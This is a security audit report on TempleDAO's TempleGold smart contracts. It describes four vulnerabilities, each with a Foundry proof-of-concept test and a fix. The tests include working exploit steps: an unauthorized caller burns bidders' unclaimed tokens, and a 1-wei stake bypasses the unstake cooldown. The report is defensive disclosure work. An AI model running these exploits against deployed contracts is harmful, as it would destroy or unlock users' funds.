# TempleGold - Findings Report

### Sponsor: TempleDAO

### Auditor: GEEK

### Dates: August 21st, 2024 - August 28th, 2024

### Number of findings:
- High: 1
- Medium: 1
- Low: 2

# High Risk Findings

## <a id='H-01'></a>H-01. Any Malicious Actor Can Cause Loss of Unclaimed `TempleGold` Tokens

## Relevant GitHub Links
https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/SpiceAuction.sol#L372-L388
https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/SpiceAuction.sol#L382

## Summary
The `burnAndNotify` function in the `SpiceAuction` contract can lead to burning of `TempleGold` tokens meant for distribution to bidders (as auction tokens). The function fails to distinguish between scenarios where `TempleGold` is the bid token versus when it's the auction token (i.e., users bid Spice tokens to receive `TempleGold` tokens) which can result in significant loss of unclaimed `TempleGold` tokens.

## Vulnerability Details
[`burnAndNotify`](https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/SpiceAuction.sol#L377-L388) function handles the burning of `TempleGold` tokens that have been collected from users after a successful spice auction. 
```javascript
    function burnAndNotify(uint256 epochId, bool useContractEth) external payable override nonReentrant {
        if (redeemedEpochs[epochId]) { revert CommonEventsAndErrors.InvalidParam(); }
        EpochInfo storage epochInfo = epochs[epochId];
        if (epochInfo.startTime == 0) { revert InvalidEpoch(); }
        if (!epochInfo.hasEnded()) { revert AuctionActive(); }
        uint256 amount = epochInfo.totalBidTokenAmount;
        if (amount == 0) { revert CommonEventsAndErrors.ExpectedNonZero(); }
        
        emit RedeemedTempleGoldBurned(epochId, amount);
        redeemedEpochs[epochId] = true;
        _burnAndNotify(amount, useContractEth);
    }
```
However, this function fails to verify that the tokens being burned are indeed `TempleGold` tokens. In the context of the `SpiceAuction` contract, [there are scenarios where `TempleGold` tokens could be used as the auction token (i.e., users bid Spice tokens to receive `TempleGold` tokens)](https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/SpiceAuction.sol#L430-L436). Therefore, in such case, the `burnAndNotify` function assumes that the bid tokens to be burned are always `TempleGold` tokens.

In short:
* The `burnAndNotify` function does not check whether `TempleGold` is the bid token or the auction token for the given epoch.
* It assumes that `totalBidTokenAmount` always represents `TempleGold` tokens bids collected from users that should be burned.
* There's no check to prevent the burning of `TempleGold` when `TempleGold` token is auction token (i.e., meant for distribution to bidders).

This opens a pathway that allows anyone to exploit and cause significant loss of funds, in terms of when `TempleGold` is set as the auction token, and users bid with other tokens (i.e., Spice tokens). After the auction ends, calling `burnAndNotify` will burn the `TempleGold` tokens (based on `totalBidTokenAmount`) that should be distributed to the bidders.

## Impact
* Unclaimed `TempleGold` tokens are lost (burned)
* Bidders lose their rightful claims to `TempleGold`

## POC
* Set up a vesting factor and Mint `TempleGold` tokens to the `treasury` to distribute to the `spiceAuction` contract for an auction
* Set up an auction where `TempleGold` tokens are used as the auction tokens
* Conduct the auction; Alice and Bob to bid `Dai` tokens (spice token) for `TempleGold` tokens
* Auction ends; Attacker calls the `burnAndNotify` function before any claim occurs
* `TempleGold` tokens (unclaimed auction tokens) are successfully burned based on `totalBidTokenAmount`
* Alice and Bob can no longer claim their auction tokens (`insufficient balance`) therefore their unclaimed `TempleGold` tokens are lost

Run command `forge test --match-test test_attacker_burns_unclaimed_Tgld` in `SpiceAuction.t.sol`

```javascript
    function test_attacker_burns_unclaimed_Tgld() public {
        {
            _setVestingFactor();
            // authorize for transfers
            vm.startPrank(executor);
            templeGold.authorizeContract(mike, true);
            templeGold.authorizeContract(treasury, true);
            skip(4 weeks);
            templeGold.mint();
            // team gnosis
            vm.startPrank(mike);
            // distribute TGLD to spice for the auction
            IERC20(templeGold).transfer(address(spice), 100 ether);
        }
        ISpiceAuction.SpiceAuctionConfig memory _config = _startAuction(true, false);
        uint256 epoch = spice.currentEpoch();
        IAuctionBase.EpochInfo memory epochInfo = spice.getEpochInfo(epoch);

        deal(daiToken, alice, 100 ether);
        deal(daiToken, bob, 100 ether);
        uint256 aliceBidAmount = 40 ether;
        uint256 bobBidAmount = 30 ether;
        uint256 totalBidAmount = aliceBidAmount + bobBidAmount;

        uint256 totalTgldAuctionTokenAmount = epochInfo.totalAuctionTokenAmount;
        emit log_named_uint("Total TempleGold Amount For Auction: ", totalTgldAuctionTokenAmount);

        address auctionToken = _config.isTempleGoldAuctionToken ? address(templeGold) : spice.spiceToken();
        uint256 totalAvailableAuctionTokenAmountBeforeAttack = IERC20(auctionToken).balanceOf(address(spice));
        assertEq(totalTgldAuctionTokenAmount, totalAvailableAuctionTokenAmountBeforeAttack);
        emit log_named_uint("Total TempleGold Amount Available For Auction Before Attack: ", totalAvailableAuctionTokenAmountBeforeAttack);

        vm.warp(epochInfo.startTime+_config.startCooldown);
        //auction begins
        vm.startPrank(alice);
        IERC20(daiToken).approve(address(spice), type(uint).max);
        spice.bid(aliceBidAmount);

        vm.startPrank(bob);
        IERC20(daiToken).approve(address(spice), type(uint).max);
        spice.bid(bobBidAmount);

        //auction ends
        vm.warp(epochInfo.endTime+_config.waitPeriod);

        //attack - demonstration
        vm.startPrank(unauthorizedUser);
        vm.expectEmit(address(spice));
        emit RedeemedTempleGoldBurned(epoch, totalBidAmount);
        spice.burnAndNotify(epoch, false);
        //attack successful - attacker burns unclaimed Tgld

        // Alice and Bob cannot claim (despite having a claimable amount) because unclaimed Tgld are burnt - attack effect
        uint256 bobClaimableAmount = spice.getClaimableForEpoch(bob, epoch);
        uint256 aliceClaimableAmount = spice.getClaimableForEpoch(alice, epoch);
        
        vm.startPrank(alice);
        vm.expectRevert();
        spice.claim(epoch);

        vm.startPrank(bob);
        vm.expectRevert();
        spice.claim(epoch);

        //attack results
        uint256 totalAvailableAuctionTokenAmountAfterAttack = IERC20(auctionToken).balanceOf(address(spice));
        emit log_named_uint("Total TempleGold Amount Available For Auction After Attack: ", totalAvailableAuctionTokenAmountAfterAttack);

        uint256 totalAuctionTokenAmountLostDueToAttack = totalAvailableAuctionTokenAmountBeforeAttack - totalAvailableAuctionTokenAmountAfterAttack;
        assertEq(totalAuctionTokenAmountLostDueToAttack, totalBidAmount);
        emit log_named_uint("Total TempleGold Amount Lost Due To Attack: ", totalAuctionTokenAmountLostDueToAttack);
    }
```
## Tools Used
Manual

## Recommendations
The `burnAndNotify` function should be updated to include a validation to check whether the bid token for the epoch is indeed `TempleGold`. If the bid token is not `TempleGold`, the function should not burn the tokens to ensure that users can claim their tokens as expected.
```diff
    function burnAndNotify(uint256 epochId, bool useContractEth) external payable override nonReentrant {
        if (redeemedEpochs[epochId]) { revert CommonEventsAndErrors.InvalidParam(); }
        EpochInfo storage epochInfo = epochs[epochId];
        if (epochInfo.startTime == 0) { revert InvalidEpoch(); }
        if (!epochInfo.hasEnded()) { revert AuctionActive(); }
+        SpiceAuctionConfig storage config = auctionConfigs[epochId];
+        (address bidToken,) = _getBidAndAuctionTokens(config);
+        if (bidToken != templeGold) {revert CommonEventsAndErrors.InvalidToken();}
        uint256 amount = epochInfo.totalBidTokenAmount;
        if (amount == 0) { revert CommonEventsAndErrors.ExpectedNonZero(); }
        
        emit RedeemedTempleGoldBurned(epochId, amount);
        redeemedEpochs[epochId] = true;
        _burnAndNotify(amount, useContractEth);
    }
```


    
# Medium Risk Findings

## <a id='M-01'></a>M-01. Any final emission, if less than `MINIMUM_MINT` (`10,000 ether`), will never be minted nor distributed.

## Relevant GitHub Links
https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/TempleGold.sol#L158-L160
https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/TempleGold.sol#L274-L279
https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/TempleGold.sol#L197-L199

## Summary
Any final emission of `TempleGold` tokens could be blocked if the calculated mint amount is less than the `MINIMUM_MINT` (`10,000 ether`). The change from `MAX_SUPPLY` to `MAX_CIRCULATING_SUPPLY` introduces a deviation between `_totalDistributed` (the total distributed tokens) and `_circulatingSupply` (the circulating supply) particularly when `TempleGold` tokens are burned, which can escalate from a situation where `TempleGold` continues minting beyond the final emission check (`_totalDistributed + mintAmount == MAX_CIRCULATING_SUPPLY`), to having to check if final emission mint amount fails the `MINIMUM_MINT` check, causing `TempleGold` [to silently drop the minting](https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/TempleGold.sol#L160) and preventing the final emission from being distributed.

## Vulnerability Details
#### Background
The [`mint()`](https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/TempleGold.sol#L153-L165) function in the `TempleGold` contract is responsible for minting new tokens based on [the time elapsed since the last mint, the set vesting factor and difference between circulating supply and maximum circulating supply](https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/TempleGold.sol#L275-L276). A check in the `mint()` function (i.e. [`_canDistribute()`](https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/TempleGold.sol#L197-L199)) ensures that minting proceeds only if the calculated mint amount is not less than `MINIMUM_MINT` (`10,000 ether`), or if the minting amount would reach the maximum circulating supply (allowing for the final mint emission to occur regardless of its size).

#### Previously
* `MAX_SUPPLY` was used to define the upper limit for the total token distribution.
* [The minting process was allowed to complete even if the final mint amount was below `MINIMUM_MINT` as long as it equaled the remaining supply needed to reach `MAX_SUPPLY`](https://github.com/Cyfrin/2024-07-templegold/blob/57a3e597e9199f9e9e0c26aab2123332eb19cc28/protocol/contracts/templegold/TempleGold.sol#L188-L190).
* The check `_totalDistributed + mintAmount == MAX_SUPPLY` ensured that the final emission would be distributed, even if it was less than `MINIMUM_MINT`.

#### After Update (Current Implementation):
In the updated implementation:
* `TempleGold` now uses `MAX_CIRCULATING_SUPPLY`.
* `_totalDistributed` tracks the total amount of tokens ever minted and distributed.
* `_circulatingSupply` tracks the total amount of tokens currently in circulation after accounting for burns.
* [The mint amount is calculated as the difference between `MAX_CIRCULATING_SUPPLY` and `_circulatingSupply`](https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/TempleGold.sol#L275-L276).
* The check `_totalDistributed + mintAmount == MAX_CIRCULATING_SUPPLY` meant to ensure that the final emission would be distributed, even if it was less than `MINIMUM_MINT` is now rendered useless (because `_totalDistributed + mintAmount` can now exceed `MAX_CIRCULATING_SUPPLY` since `_totalDistributed` doesn't track burns therefore there will still be mintable amount).

#### Root Cause
The issue arises because `_totalDistributed` does not account for tokens that have been burned, meaning it continues to track the total amount of tokens ever minted, while `_circulatingSupply` reflects the actual supply in circulation. Since the mint amount is calculated based on the difference between `MAX_CIRCULATING_SUPPLY` and `_circulatingSupply`, this means that the final emission check `_totalDistributed + mintAmount == MAX_CIRCULATING_SUPPLY` is no longer sufficient to ensure the final mint occurs regardless of the mint amount. Therefore, if the final mint amount is less than `MINIMUM_MINT`, the `_canDistribute()` function will return `false` and fail the minting, preventing the final emission from being minted and distributed. 
```diff
function _canDistribute(uint256 mintAmount) private view returns (bool) {
-        return mintAmount != 0 && _totalDistributed + mintAmount == MAX_CIRCULATING_SUPPLY ? true : mintAmount >= MINIMUM_MINT;
    }
```
```javascript
 /// @dev no op silently
    if (!_canDistribute(mintAmount)) { return; }
```

## Impact
* The final emission, if less than `MINIMUM_MINT` (`10,000 ether`), will never be minted nor distributed.

## POC
* Vesting factor is set high for fast emission (to quickly mint max circulating supply and show impact)
* 5 days later `TempleGold` is minted and distributed
* Assume users acquired some `TempleGold` (`9000 ether`) from `DaiAuctions` and used it to acquire spice tokens in `spiceAuctions` (therefore, the acquired `TempleGold`amount is subject to burn)
> Note: Burning is conducted by `spiceAuction` contract but for the sake of this test, `DaiAuction` contract is used.
* Try to mint the remaining mintable supply after burning (i.e. final emission).
* Mint and distribution fails because the remaining mintable supply (`9000 ether`) is less than `MINIMUM_MINT` (`10,000 ether`), while the expectation was for final emission to mint and distribute, even if it was less than `MINIMUM_MINT`.

Run command `forge test --match-test test_final_tgld_emission_stuck` in `TempleGold.t.sol`

```javascript
    function test_final_tgld_emission_stuck() public {
        vm.startPrank(executor);
        //set vesting factor high for fast emissions to reach max circulating supply
        ITempleGold.VestingFactor memory _factor = _getVestingFactor();
        _factor.value = 35;
        _factor.weekMultiplier = 35;
        templeGold.setVestingFactor(_factor);
        skip(5 days);
        uint256 _expectedAmount = templeGold.getMintAmount();

        ITempleGold.DistributionParams memory _params = templeGold.getDistributionParameters();
        uint256 stakingAmount = _params.staking * _expectedAmount / 100 ether;
        uint256 gnosisAmount = _params.gnosis * _expectedAmount / 100 ether;
        uint256 daiGoldAuctionAmount = _params.daiGoldAuction * _expectedAmount / 100 ether;
        vm.expectEmit(address(templeGold));
        emit Distributed(stakingAmount, daiGoldAuctionAmount, gnosisAmount, block.timestamp);
        templeGold.mint();

        //Assume some templeGold allocation for DaiGoldAuction (acquired by users)    
        //is successfully used for Spice Auction by users (therefore burn)
        vm.startPrank(address(daiGoldAuction));
        uint256 successfulSpiceAuctionBidAmount = 9000 ether; //(i.e. 9000e18 templeGold)
        templeGold.burn(successfulSpiceAuctionBidAmount);

        uint256 remainingMintableSupply = templeGold.MAX_CIRCULATING_SUPPLY() - templeGold.totalSupply();
        emit log_named_uint("Final Mintable Emission: ", remainingMintableSupply);

        //mint for final emission
        skip(1 days);
        emit log_named_uint("Mintable Amount: ", templeGold.getMintAmount());
        assertEq(templeGold.canDistribute(), false);
        //nothing is minted therefore last emission stuck. Reason: less than minimum mint
        templeGold.mint();

    }
```
## Tools Used
Manual

## Recommendations
Update the `_canDistribute` function to use `_circulatingSupply` instead of `_totalDistributed`:
```diff
function _canDistribute(uint256 mintAmount) private view returns (bool) {
+        return mintAmount != 0 && _circulatingSupply + mintAmount == MAX_CIRCULATING_SUPPLY ? true : mintAmount >= MINIMUM_MINT;
-        return mintAmount != 0 && _totalDistributed + mintAmount == MAX_CIRCULATING_SUPPLY ? true : mintAmount >= MINIMUM_MINT;
    }
```


# Low Risk Findings

## <a id='L-01'></a>L-01. Previous bug on Incorrect templeGold minting due to unresolved accumulation in `TempleGold::setVestingFactor` not mitigated properly.             

## Relevant GitHub Links
https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/TempleGold.sol#L133-L140
https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/TempleGold.sol#L137-L138

## Summary
The previous bug on [Incorrect `templeGold` minting due to unresolved accumulation in `TempleGold::setVestingFactor`](https://codehawks.cyfrin.io/c/2024-07-templegold/s/547) is not mitigated properly. 

## Vulnerability Details
In the `TempleGold` contract, at [Line 135](https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/TempleGold.sol#L135), the `VestingFactor` is updated directly without resolving the tokens accumulated under the previous `VestingFactor`. The core issue lies in how the minting function calculates the amount of tokens to be minted after the `VestingFactor` is changed using the new `VestingFactor`.
```javascript
    function setVestingFactor(VestingFactor calldata _factor) external override onlyOwner {
        if (_factor.value == 0 || _factor.weekMultiplier == 0) { revert CommonEventsAndErrors.ExpectedNonZero(); }
        @> vestingFactor = _factor;
        /// @dev initialize
        if (lastMintTimestamp == 0) { lastMintTimestamp = uint32(block.timestamp); }
        @> else { mint(); }
        emit VestingFactorSet(_factor.value, _factor.weekMultiplier);
    }
```
### Problematic Flow:
* Day 1:
Minting occurs at the original `VestingFactor` rate.

* Day 2:
The `VestingFactor` is doubled by calling `setVestingFactor`, but the tokens accumulated from Day 1 are not properly resolved before this change.

### Expected Behavior:
* The protocol should have calculated the mint amount for Day 1 using the original `VestingFactor` and then used the new `VestingFactor` for Day 2, leading to a total mint amount equal to `3 * first_day_mint_amount`.

### Actual Behavior:
* The protocol incorrectly applies the new `VestingFactor` to both days, resulting in an incorrect mint amount of `4 * first_day_mint_amount`.

### Root Cause:
* The issue arises because the `mint()` function, which should resolve the tokens accumulated under the previous `VestingFactor`, is called after updating the `VestingFactor`. This causes the mint amount to be calculated using the new `VestingFactor` for all accumulated time, leading to unpredictable and incorrect token emissions.

### Incorrect Fix:
* The intended fix was to call `mint()` before updating the `VestingFactor` to ensure that the accumulated tokens are correctly calculated based on the old `VestingFactor`. However, the current implementation still calls `mint()` but after setting the new `VestingFactor`, which does not mitigate the issue and results in the same problem as before.


## Impact
[Same as previous impact](https://codehawks.cyfrin.io/c/2024-07-templegold/s/547).

## POC
* On the first day, minting follows the normal vesting factor rate.
* On the second day, the vesting factor is doubled.
* Expected behavior is that the first day follows the old rate and the second day follows the doubled rate, making the total equivalent to three days at the normal rate (i.e. 3x)
* However, when the vesting factor is changed, `mint()` is called after it's changed rather than before. Therefore, protocol will incorrectly assume and both days are minted at the doubled rate (i.e. 4x).

Run command `forge test --match-test test_setVestingFactorUnresolved_tgld -vvvv` in `TempleGold.t.sol`

```javascript
    function test_setVestingFactorUnresolved_tgld() public {
        vm.startPrank(executor);
        ITempleGold.VestingFactor memory _factor = _getVestingFactor();
        //set to mint at a lower rate
        _factor.value = 70;
        _factor.weekMultiplier = 1 weeks;

        templeGold.setVestingFactor(_factor);
        // pass one day
        uint256 mintTime = block.timestamp + 1 days;
        vm.warp(mintTime);
        uint256 first_day_mint_amount = templeGold.getMintAmount();
        emit log_named_uint("mintAmount: ", templeGold.getMintAmount());
        //Note:"mintAmount" is the amount to distribute when mint is called

        //set to mint at a faster rate (i.e. 2x of previous rate)
        _factor.value /= 2;
        templeGold.setVestingFactor(_factor);

        //Note:When setting vesting factor, mint() is now called. "one_day_mint_amount"
        //is the amount to distribute, however "one_day_mint_amount" x2 is distributed.
        //Why? mint() is called after setting the new vesting factor rather than before.
        //(check -> emit Distributed event)
        uint256 distributed_mint_amount = first_day_mint_amount * 2;

        // pass one day again
        mintTime += 1 days;
        vm.warp(mintTime);
        uint256 second_day_mint_amount = templeGold.getMintAmount();
        uint256 final_mint_amount = second_day_mint_amount + distributed_mint_amount;
        emit log_named_uint("finalMintAmount: ", final_mint_amount);

        //note expected:
        // first day:  1 day * _factor
        // second day: first day * 2
        // final: first day + second day = 3 * first_day_mint_amount
        vm.expectRevert();
        assertEq(final_mint_amount, 3 * first_day_mint_amount);
        //note actual:
        // first day: 1 day * _factor (accrued), but 1 day * 2x _factor (distributed) 
        // second day: first day * 2 
        // final: 1 day * 2x _factor (distributed) + second day =  4 * first_day_mint_amount
    }
```

## Tools Used

Manual

## Recommendations

Follow the mitigation from the previous report properly. Call `mint()` before setting the new `VestingFactor` to resolve any tokens accumulated under the previous `VestingFactor`.
```diff
    function setVestingFactor(VestingFactor calldata _factor) external override onlyOwner {
        if (_factor.numerator == 0 || _factor.denominator == 0) { revert CommonEventsAndErrors.ExpectedNonZero(); }
        if (_factor.numerator > _factor.denominator) { revert CommonEventsAndErrors.InvalidParam(); }
+      if (lastMintTimestamp == 0) { lastMintTimestamp = uint32(block.timestamp); }
+      else { mint() }
        vestingFactor = _factor;
        /// @dev initialize
-       if (lastMintTimestamp == 0) { lastMintTimestamp = uint32(block.timestamp); }
-        else { mint(); }
        emit VestingFactorSet(_factor.numerator, _factor.denominator);
    }
```

## <a id='L-02'></a>L-02. Users can manipulate their `unstakeTime` each time `UnstakeCooldown` period is changed (reduced).

## Relevant GitHub Links
https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/TempleGoldStaking.sol#L415
https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/TempleGoldStaking.sol#L260-L261

## Summary
Users can manipulate their `unstakeTime` each time `UnstakeCooldown` period is changed (reduced) by the `onlyElevatedAccess` admin. The `_applyStake` function resets the `unstakeTime` each time a user stakes, which allows to bypass any initial `unstakeTime`.

## Vulnerability Details
In `TempleGoldStaking` contract, when users `stake` `Temple` tokens, they are obligated or committed to wait for a [cooldown period](https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/TempleGoldStaking.sol#L415) before being able to `unstake`, as set by the `onlyElevatedAccess` admin using the [`setUnstakeCooldown`](https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/TempleGoldStaking.sol#L87-L90) function:
```javascript
/**
 * @notice Set unstake cooldown
 * @param _period Cooldown period. Zero value accepted to disable cooldown feature
 */
function setUnstakeCooldown(uint32 _period) external override onlyElevatedAccess {
    @> unstakeCooldown = _period;
    emit UnstakeCooldownSet(_period);
}
```
```javascript
    function _applyStake(address _for, uint256 _amount) internal updateReward(_for) {
        totalSupply += _amount;
        _balances[_for] += _amount;
        @> unstakeTimes[_for] = block.timestamp + unstakeCooldown;
        emit Staked(_for, _amount);
    }
```    
Each time a user perform any new additional `stakes`, the `unstakeTimes` is reset for the account to start again. However, the `stake` function does not account for scenarios where the `onlyElevatedAccess` admin changes (reduces) the `unstakeCooldown` period after a user has already staked. This opens up an opportunity for users to manipulate their `unstakeTime` by staking a minimal amount (for as low as `1 wei`), allowing them to bypass the initial committed time.

### Problematic Flow:
* Initial Stake:
A user `stakes` an amount, and their `unstakeTime` is set based on the current `unstakeCooldown`.

* Cooldown Period Changed:
The `onlyElevatedAccess` admin reduces the `unstakeCooldown` period.

* Malicious Action:
The user `stakes` a very small amount (e.g., `1 wei`) after the cooldown period is reduced. This action updates their `unstakeTime` to a new, earlier time based on the reduced cooldown.

* Unstake:
The user can now `unstake` earlier than initially committed time.

### Root Cause:
The root cause lies in the [`_applyStake`](https://github.com/Cyfrin/2024-08-temple-mitigation/blob/365ff8e5ee9535589a8c1cce8a12e67d80ee6893/protocol/contracts/templegold/TempleGoldStaking.sol#L415) function, where the `unstakeTime` is recalculated each time a user stakes, without considering the previous `unstakeTime`:

```diff
function _applyStake(address _for, uint256 _amount) internal updateReward(_for) {
    totalSupply += _amount;
    _balances[_for] += _amount;
-    unstakeTimes[_for] = block.timestamp + unstakeCooldown;
    emit Staked(_for, _amount);
}
```
Each time a user `stakes`, their `unstakeTime` is reset to the current `block timestamp` plus the set `unstakeCooldown`. This allows users to manipulate their `unstakeTime` by performing additional stakes (with minimal amount) after the cooldown period is reduced.

## Impact
* `unstake` earlier than intended
* Bypass cooldown period
* Unfair advantage

## POC
* `unstakeCooldown` is initially set for `1 week`
* Alice `stakes` 100 `Temple` tokens set to `unstake` after `1 week`
* 2 days later admin changes (reduces) the `unstakeCooldown` (Assume to zero to show maximum impact) 
* Alice notices the change and to take advantage of the change `stakes` `1 wei` with the aim of changing her `unstakeTime`
* Alice's `unstakeTime` is changed which allows Alice to be able to `unstake` right away 

Run command `forge test --match-test test_early_withdraw_due_to_unlocktime_changes` in `TempleGoldStaking.t.sol`

```javascript
    function test_early_withdraw_due_to_unlocktime_changes() public {
        {
            //initially sets unstakeCooldown for 1 week
            _setUnstakeCooldown();
            _setVestingFactor();
        }
        skip(3 days);
        
        uint256 initialStakeAmount = 100 ether;
        {
            //Alice stakes (set to commit for at least 1 week)
            vm.startPrank(alice);
            deal(address(templeToken), alice, 1000 ether, true);
            _approve(address(templeToken), address(staking), type(uint).max);
            staking.stake(initialStakeAmount);
            _distributeRewards(alice);
            emit log_named_uint("Alice's Initial UnstakeTime: ", staking.unstakeTimes(alice));
        }

        {
            skip(2 days);
            //2 days later, admin changes unstakeCooldown (assume zero to show maximum impact)
            vm.startPrank(executor);
            vm.expectEmit(address(staking));
            emit UnstakeCooldownSet(0);
            staking.setUnstakeCooldown(0);
            assertEq(staking.unstakeCooldown(), 0);
        }

        uint256 maliciousStakeAmount = 1 wei;
        {
            //Alice decides to take advantage of the unstakeCooldown change and
            //stakes as low as 1 wei with the aim of changing her unstakeTime
            vm.startPrank(alice);
            staking.stake(maliciousStakeAmount);
            emit log_named_uint("Alice's UnstakeTime After: ", staking.unstakeTimes(alice));
            assertEq(staking.unstakeTimes(alice), block.timestamp);

            //Alice can now unstake/withdraw without waiting anymore
            uint256 fullAmountwithdraw = initialStakeAmount + maliciousStakeAmount;
            vm.expectEmit(address(staking));
            emit Withdrawn(alice, alice, fullAmountwithdraw);
            staking.withdraw(fullAmountwithdraw, true);
        }

    }
```
## Tools Used
Manual

## Recommendations
To mitigate this issue, the `unstakeTime` should only be updated if the new calculated time is later than the existing `unstakeTime`. This ensures that users cannot reduce their `cooldown` period by staking additional amounts after the cooldown period has been shortened by the admin. This ensures that the `unstakeTime` can only be extended, not shortened.

```diff
function _applyStake(address _for, uint256 _amount) internal updateReward(_for) {
    totalSupply += _amount;
    _balances[_for] += _amount;
-    unstakeTimes[_for] = block.timestamp + unstakeCooldown;
+    if (unstakeTimes[_for] < block.timestamp + unstakeCooldown) {
+    unstakeTimes[_for] = block.timestamp + unstakeCooldown;
+ }
    emit Staked(_for, _amount);
}
```
